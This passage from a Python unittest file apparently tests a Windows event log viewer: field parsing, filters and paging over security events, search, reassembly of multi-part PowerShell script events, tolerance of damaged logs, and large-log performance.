        own = [(m["label"], lines(m["value"])) for m in types["more"][1:]]
        self.assertEqual(own[:len(windows[9]) // 2], list(zip(windows[9][::2], windows[9][1::2])))
        self.assertEqual(types["more"][0]["value"], "2026-03-13 23:41:00.1234567")
        system = dict(own[len(windows[9]) // 2:])
        self.assertEqual({k: system[k] for k in ("Level", "Process", "Thread", "Task", "Opcode", "Version", "Keywords", "Record number", "Written by account", "Provider id")},
                         {"Level": "Error", "Process": "1234", "Thread": "5678", "Task": "7", "Opcode": "1", "Version": "3", "Keywords": "0x8020000000000000", "Record number": "1", "Written by account": SID,
                          "Provider id": "{54849625-5478-4994-a5ba-3e3b0328c30d}"})
        self.assertEqual([m["label"] for m in types["second"][:3]], ["Time (UTC)", "Value 1", "Value 2"])  # values with no name
        self.assertEqual((types["title"], types["total"], types["providers"]), ("Application event log", 59, 4))
        self.assertLessEqual(types["longest"], 300)

    def test_filters_and_pages(self):
        s = self.out["look"]["security"]
        self.assertTrue(s["noAsk"] and s["page"] and s["otherSort"])
        self.assertEqual((s["pastEnd"], s["noRows"], s["oddAsk"]), (0, 0, 32))
        self.assertEqual([r[0] for r in s["oldest"]], [T, T + 60, T + 120])
        self.assertEqual([r[1][:4] for r in s["byId"]], ["1102", "4624", "4624", "4624"])
        self.assertEqual([r[1][:4] for r in s["byIdDown"]], ["5140", "4756"])
        ids = {f["id"]: f for f in s["filters"]}
        self.assertEqual([f["label"] for f in s["filters"]], ["Event number", "Level", "Provider"])
        self.assertEqual(ids["id"]["options"][:3], [{"value": "4624", "label": "4624 Signed in", "n": 14}, {"value": "4625", "label": "4625 Failed to sign in", "n": 2}, {"value": "4688", "label": "4688 Program started", "n": 2}])
        self.assertEqual(ids["level"]["options"], [{"value": "4", "label": "Information", "n": 32}])
        self.assertEqual([o["n"] for o in ids["provider"]["options"]], [31, 1])
        # what is ticked in one filter does not empty it, and does change the counts of the others
        self.assertEqual(s["picked"], [16, 17, [{"value": "Microsoft-Windows-Security-Auditing", "label": "Security-Auditing", "n": 16}]])
        self.assertEqual((s["pickedBoth"], s["pickedNone"]), (1, [{"value": "31337", "label": "31337", "n": 0}]))
        many = self.out["look"]["many"]
        self.assertEqual((many["total"], many["rows"], many["ids"], many["keeps"], many["sorted"]), (1300, 1000, 60, True, True))
        self.assertEqual([o["label"] for o in many["levels"]], ["Critical", "Error", "Warning", "Information", "Verbose"])

    def test_search(self):
        q = self.out["look"]["security"]["q"]
        self.assertEqual((q["address"], q["caps"], q["words"], q["number"], q["nothing"]), (1, 1, 2, 1, 0))
        self.assertEqual((q["name"], q["filtered"]), (5, 2))
        self.assertEqual({o["value"]: o["n"] for o in q["counts"]}, {"4624": 1, "4625": 2, "5140": 1})

    def test_a_script_in_several_parts_is_one_row(self):
        s = self.out["look"]["scripts"]
        self.assertEqual((s["total"], s["text"]), (3, ["First-Second-Third", "Alone", "Some-Of-it"]))
        self.assertEqual(s["notes"], ["2 long PowerShell scripts were written as several events. Each is one row here, with its parts put together."])
        self.assertEqual(s["cells"][0][3], "C:\\Scripts\\long.ps1. First-Second-Third")
        self.assertEqual(s["written"], ["3 of 3 parts, record numbers 1, 2, 4", None, "2 of 4 parts, record numbers 5, 6. Not in this log: part 2, 4"])
        self.assertEqual((s["across"], s["last"]), (1, 1))  # text that runs over the end of a part is found

    def test_look_at_damage(self):
        d = self.out["look"]["damage"]
        self.assertEqual(d["threw"], [])
        self.assertGreater(d["tried"], 250)
        self.assertGreater(d["bad"], 10)  # an event cut short shows what there is, and says so
        self.assertEqual(d["asks"], [60, True])
        self.assertLess(d["slowest"], 8000)
        self.assertEqual((d["empty"]["total"], d["empty"]["rows"], d["empty"]["notes"]), (0, [], ["The log has no events in it."]))

    def test_look_at_a_large_log(self):
        large = self.out["look"]["large"]
        self.assertGreater(large["megabytes"], 50)
        self.assertEqual((large["total"], large["found"]), (90000, 60))
        self.assertLess(large["ms"]["opened"], 5000)
        self.assertLess(max(large["ms"]["first"], large["ms"]["page"], large["ms"]["again"]), 1000)
        self.assertLess(large["ms"]["search"], 10000)

    def test_what_the_maker_will_not_write(self):
        self.assertEqual(self.out["refused"], {
            "large": "Event 1 is too large for an event log: an event has to fit in 64 KB.",
            "textFirst": "In <Data> text comes before a value. Put the value first, or the text in a value.",
            "plainValue": "An event's own part with no template cannot have values.",
            "kind": "\"nonsense\" is not a kind of value.",
            "sid": "\"j.example\" is not a SID.",
        })


if __name__ == "__main__":
    if "--ask-windows" in sys.argv:
        with tempfile.TemporaryDirectory() as folder:
            shutil.copy(DATA / "types.evtx", folder)
            rows = ask_windows(folder)["types.evtx"]
        text = "[\n" + ",\n".join(json.dumps(row, ensure_ascii=True) for row in rows) + "\n]\n"
        (DATA / "types.windows.json").write_text(text, encoding="utf-8", newline="\n")
        print(f"{len(rows)} events written to {DATA / 'types.windows.json'}")
    else:
        unittest.main()
